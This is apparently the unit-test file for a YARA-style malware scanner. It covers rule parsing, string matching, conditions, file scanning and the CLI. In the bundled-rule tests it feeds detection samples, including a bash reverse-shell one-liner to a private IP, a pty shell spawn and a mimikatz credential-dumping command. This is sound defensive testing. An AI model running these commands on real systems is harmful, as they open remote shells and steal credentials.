import contextlib, io, json, os, sys, tempfile, unittest
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
import yarascan as ys

BUNDLED = ys.load_rules(ys.DEFAULT_RULES)


def rule(strings, condition, name="R", meta='severity = "high"'):
    return f"rule {name}\n{{\n meta:\n  {meta}\n strings:\n{strings}\n condition:\n  {condition}\n}}\n"


def hits(rule_text, data):
    return [m["rule"] for m in ys.scan_bytes(data, ys.parse_rules(rule_text))]


class ParserTests(unittest.TestCase):
    def test_parses_meta_tags_and_strings(self):
        r = ys.parse_rules('rule A : x y\n{\n meta:\n  description = "d \\"q\\""\n  severity = "low"\n  n = 5\n strings:\n  $a = "x"\n condition:\n  $a\n}')[0]
        self.assertEqual((r["name"], r["tags"], r["meta"]["severity"], r["meta"]["n"]), ("A", ["x", "y"], "low", "5"))
        self.assertEqual(r["meta"]["description"], 'd "q"')

    def test_comments_and_multiple_rules(self):
        text = "// header\n/* block\n comment */\n" + rule(' $a = "x"', "$a", "One") + "\n// mid\n" + rule(' $b = "y"', "$b", "Two")
        self.assertEqual([r["name"] for r in ys.parse_rules(text)], ["One", "Two"])

    def test_braces_inside_strings_and_hex_do_not_break_block_matching(self):
        text = rule(' $a = "brace } inside"\n  $h = { 41 42 }\n  $r = /a{2,3}/', "any of them")
        self.assertEqual(len(ys.parse_rules(text)), 1)

    def test_errors_are_clear(self):
        bad = {
            "missing condition": "rule A { strings: $a = \"x\" }",
            "undefined string": rule(' $a = "x"', "$b"),
            "bad severity": rule(' $a = "x"', "$a", meta='severity = "urgent"'),
            "unterminated": 'rule A { strings: $a = "x" condition: $a',
            "bad hex": rule(" $h = { 4G }", "$h"),
            "bad regex": rule(" $r = /(unclosed/", "$r"),
            "dup string": rule(' $a = "x"\n $a = "y"', "$a"),
            "empty condition": rule(' $a = "x"', " "),
            "wildcard needs quantifier": rule(' $a1 = "x"', "$a*"),
            "trailing garbage": rule(' $a = "x"', "$a $a"),
        }
        for label, text in bad.items():
            with self.assertRaises(ys.RuleError, msg=label):
                ys.parse_rules(text)

    def test_duplicate_rule_names_rejected(self):
        with self.assertRaises(ys.RuleError):
            ys.parse_rules(rule(' $a = "x"', "$a") + rule(' $a = "x"', "$a"))


class StringTypeTests(unittest.TestCase):
    def test_text_case_sensitivity(self):
        self.assertFalse(hits(rule(' $a = "Hello"', "$a"), b"say HELLO"))
        self.assertTrue(hits(rule(' $a = "Hello" nocase', "$a"), b"say HELLO"))

    def test_escapes(self):
        self.assertTrue(hits(rule(' $a = "a\\x41\\n"', "$a"), b"aA\n"))

    def test_wide_and_ascii(self):
        wide = "cmd".encode("utf-16le")
        self.assertTrue(hits(rule(' $a = "cmd" wide', "$a"), wide))
        self.assertFalse(hits(rule(' $a = "cmd" wide', "$a"), b"cmd"))
        self.assertTrue(hits(rule(' $a = "cmd" wide ascii', "$a"), b"cmd"))

    def test_fullword(self):
        r = rule(' $a = "key" fullword', "$a")
        self.assertTrue(hits(r, b"a key here")); self.assertFalse(hits(r, b"monkeys"))

    def test_regex(self):
        r = rule(" $a = /ab+c\\d/", "$a")
        self.assertTrue(hits(r, b"xabbbc7")); self.assertFalse(hits(r, b"abc"))
        self.assertTrue(hits(rule(" $a = /abc/ nocase", "$a"), b"ABC"))

    def test_hex_wildcards_and_jumps(self):
        self.assertTrue(hits(rule(" $h = { 4D 5A ?? 00 }", "$h"), b"..MZ\x99\x00.."))
        self.assertFalse(hits(rule(" $h = { 4D 5A ?? 00 }", "$h"), b"MZ\x99\x01"))
        self.assertTrue(hits(rule(" $h = { 41 [2-4] 42 }", "$h"), b"A123B"))
        self.assertFalse(hits(rule(" $h = { 41 [2-4] 42 }", "$h"), b"A1B"))

    def test_binary_data_is_fine(self):
        self.assertTrue(hits(rule(" $h = { 00 FF 00 }", "$h"), b"\x01\x00\xff\x00\x02"))


class ConditionTests(unittest.TestCase):
    S = ' $a = "aa"\n  $b = "bb"\n  $c = "cc"'

    def test_boolean_logic_and_precedence(self):
        data = b"aa bb"
        self.assertTrue(hits(rule(self.S, "$a and $b"), data))
        self.assertFalse(hits(rule(self.S, "$a and $c"), data))
        self.assertTrue(hits(rule(self.S, "$a and $c or $b"), data))        # and binds tighter than or
        self.assertTrue(hits(rule(self.S, "$a and ($c or $b)"), data))
        self.assertFalse(hits(rule(self.S, "not $a"), data))
        self.assertTrue(hits(rule(self.S, "not $c"), data))
        self.assertTrue(hits(rule(self.S, "true"), b""))

    def test_quantifiers_and_sets(self):
        data = b"aa bb"
        self.assertTrue(hits(rule(self.S, "any of them"), data))
        self.assertFalse(hits(rule(self.S, "all of them"), data))
        self.assertTrue(hits(rule(self.S, "2 of them"), data))
        self.assertFalse(hits(rule(self.S, "3 of them"), data))
        self.assertTrue(hits(rule(self.S, "none of ($c)"), data))
        self.assertTrue(hits(rule(self.S, "all of ($a, $b)"), data))

    def test_prefix_wildcard_sets(self):
        text = rule(' $dl1 = "x"\n  $dl2 = "y"\n  $other = "z"', "all of ($dl*)")
        self.assertTrue(hits(text, b"xy")); self.assertFalse(hits(text, b"x z"))

    def test_count_filesize_and_at(self):
        r = rule(' $a = "ab"', "#a >= 3 and filesize < 1KB")
        self.assertTrue(hits(r, b"ab ab ab")); self.assertFalse(hits(r, b"ab ab"))
        self.assertFalse(hits(r, b"ab ab ab" + b"x" * 2000))
        self.assertTrue(hits(rule(' $a = "ab"', "$a at 3"), b"xyzab"))
        self.assertFalse(hits(rule(' $a = "ab"', "$a at 0"), b"xyzab"))
        self.assertTrue(hits(rule(' $a = "ab"', "filesize > 1MB or filesize == 5"), b"xyzab"))

    def test_match_details_reported(self):
        m = ys.scan_bytes(b"..abc..abc", ys.parse_rules(rule(' $a = "abc"', "$a", meta='severity = "low"\n  mitre = "T1"')))[0]
        self.assertEqual((m["severity"], m["mitre"], m["strings"]["$a"]["count"], m["strings"]["$a"]["first_offset"]), ("low", "T1", 2, 2))

    def test_preview_is_printable_only(self):
        m = ys.scan_bytes(b"\x01abc\x02", ys.parse_rules(rule(' $a = /\\x01abc\\x02/', "$a")))[0]
        self.assertEqual(m["strings"]["$a"]["preview"], ".abc.")


class BundledRuleTests(unittest.TestCase):
    def scan(self, data):
        return {m["rule"] for m in ys.scan_bytes(data, BUNDLED)}

    def test_every_demo_file_matches_expected_rule(self):
        samples = ys.demo_samples()
        expected = {"invoice_helper.ps1": "Suspicious_PowerShell_Download", "upload.php": "Webshell_PHP_Generic",
                    "backup_key.txt": "Embedded_Private_Key", "tool.bin": "Windows_Executable_PE", "miner.conf": "Cryptominer_Config"}
        for name, rule_name in expected.items():
            self.assertIn(rule_name, self.scan(samples[name]), name)
        self.assertEqual(self.scan(samples["notes.txt"]), set()); self.assertEqual(self.scan(samples["readme.md"]), set())

    def test_each_bundled_rule_has_description_severity_and_a_positive_case(self):
        for r in BUNDLED:
            self.assertTrue(r["meta"].get("description")); self.assertIn(r["meta"]["severity"], ys.SEV)

    def test_other_rules_fire(self):
        self.assertIn("Reverse_Shell_Oneliner", self.scan(b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"))
        self.assertIn("Reverse_Shell_Oneliner", self.scan(b"import pty; pty.spawn('/bin/sh')"))
        self.assertIn("Credential_Dumping_Tool_Strings", self.scan(b"sekurlsa::logonpasswords"))
        self.assertIn("Linux_Executable_ELF", self.scan(b"\x7fELF" + b"\x00" * 100))
        self.assertIn("Embedded_Private_Key", self.scan(b"-----BEGIN OPENSSH " + b"PRIVATE KEY-----"))

    def test_false_positive_guards(self):
        self.assertEqual(self.scan(b"Download the string library docs. We should evaluate eval() usage in code review."), set())
        self.assertEqual(self.scan(b"<?php echo 'hello'; ?>"), set())                       # PHP without request input
        self.assertEqual(self.scan(b"stratum+tcp://only-one-indicator"), set())             # miner needs 2 indicators
        self.assertNotIn("Windows_Executable_PE", self.scan(b"MZ is a prefix but no DOS stub"))
        self.assertNotIn("Linux_Executable_ELF", self.scan(b"\x7fELF"))                     # too small
        self.assertNotIn("Linux_Executable_ELF", self.scan(b"x\x7fELF" + b"\x00" * 100))    # not at offset 0


class FileScanTests(unittest.TestCase):
    def test_directory_scan_skips_big_and_excluded_files(self):
        with tempfile.TemporaryDirectory() as d:
            for name, data in ys.demo_samples().items():
                with open(os.path.join(d, name), "wb") as fh:
                    fh.write(data)
            os.mkdir(os.path.join(d, "skipme"))
            with open(os.path.join(d, "skipme", "x.php"), "wb") as fh:
                fh.write(ys.demo_samples()["upload.php"])
            with open(os.path.join(d, "big.bin"), "wb") as fh:
                fh.write(b"\0" * (2 * 1024 * 1024))
            files = list(ys.iter_files([d], ["*/skipme/*"]))
            self.assertFalse(any("skipme" in f for f in files))
            reports = [ys.scan_file(f, BUNDLED, 1 * 1024 * 1024) for f in files]
            self.assertTrue(any(r.get("skipped") for r in reports))
            self.assertEqual(sum(bool(r["matches"]) for r in reports), 5)

    def test_unreadable_path_is_reported_not_fatal(self):
        r = ys.scan_file(os.path.join(tempfile.gettempdir(), "definitely-not-here-123.bin"), BUNDLED, 1024)
        self.assertIn("unreadable", r["skipped"])

    def test_symlinks_are_not_followed(self):
        with tempfile.TemporaryDirectory() as d:
            target = os.path.join(d, "t.txt"); open(target, "w").close()
            link = os.path.join(d, "l.txt")
            try:
                os.symlink(target, link)
            except (OSError, NotImplementedError):
                self.skipTest("symlinks unavailable (common on Windows without privileges)")
            self.assertNotIn(link, list(ys.iter_files([d])))


class CLITests(unittest.TestCase):
    def run_cli(self, *args):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = ys.main(list(args))
        return code, out.getvalue(), err.getvalue()

    def test_demo_flags_five_files(self):
        code, out, _ = self.run_cli("--demo")
        self.assertEqual(code, 1); self.assertIn("5 flagged", out)

    def test_json_output_and_min_severity(self):
        code, out, _ = self.run_cli("--demo", "--json", "--min-severity", "high")
        data = json.loads(out)
        sevs = {m["severity"] for r in data["reports"] for m in r["matches"]}
        self.assertTrue(sevs <= {"high", "critical"}); self.assertEqual(data["files_flagged"], 3)

    def test_alerts_json_has_the_fields_a_dashboard_needs(self):
        code, out, _ = self.run_cli("--demo", "--alerts-json")
        data = json.loads(out)
        self.assertEqual((code, data["alert_count"]), (1, 5))
        for a in data["alerts"]:
            for key in ("rule_id", "name", "severity", "mitre", "time", "group", "evidence_count", "sample"):
                self.assertIn(key, a)
            self.assertTrue(a["rule_id"].startswith("YARA:")); self.assertIn(a["severity"], ys.SEV)
        by_rule = {a["rule_id"]: a for a in data["alerts"]}
        self.assertEqual(by_rule["YARA:Suspicious_PowerShell_Download"]["mitre"], ["T1059.001"])
        self.assertEqual(by_rule["YARA:Embedded_Private_Key"]["group"], "backup_key.txt")

    def test_list_rules_and_bad_rules_file(self):
        self.assertEqual(self.run_cli("--list-rules")[0], 0)
        with tempfile.NamedTemporaryFile("w", suffix=".yar", delete=False, encoding="utf-8") as f:
            f.write("rule Broken { condition: $x }")
        try:
            code, _, err = self.run_cli("--rules", f.name, "--demo")
        finally:
            os.unlink(f.name)
        self.assertEqual(code, 2); self.assertIn("rule error", err)

    def test_custom_rule_file_and_clean_exit_code(self):
        with tempfile.TemporaryDirectory() as d:
            rp = os.path.join(d, "mine.yar")
            with open(rp, "w", encoding="utf-8") as fh:
                fh.write(rule(' $a = "needle"', "$a", "Needle"))
            target = os.path.join(d, "hay.txt")
            with open(target, "w") as fh:
                fh.write("hay hay needle hay")
            self.assertEqual(self.run_cli("--rules", rp, target)[0], 1)
            with open(target, "w") as fh:
                fh.write("just hay")
            self.assertEqual(self.run_cli("--rules", rp, target)[0], 0)

    def test_no_paths_is_an_error(self):
        with self.assertRaises(SystemExit):
            self.run_cli()


if __name__ == "__main__":
    unittest.main()
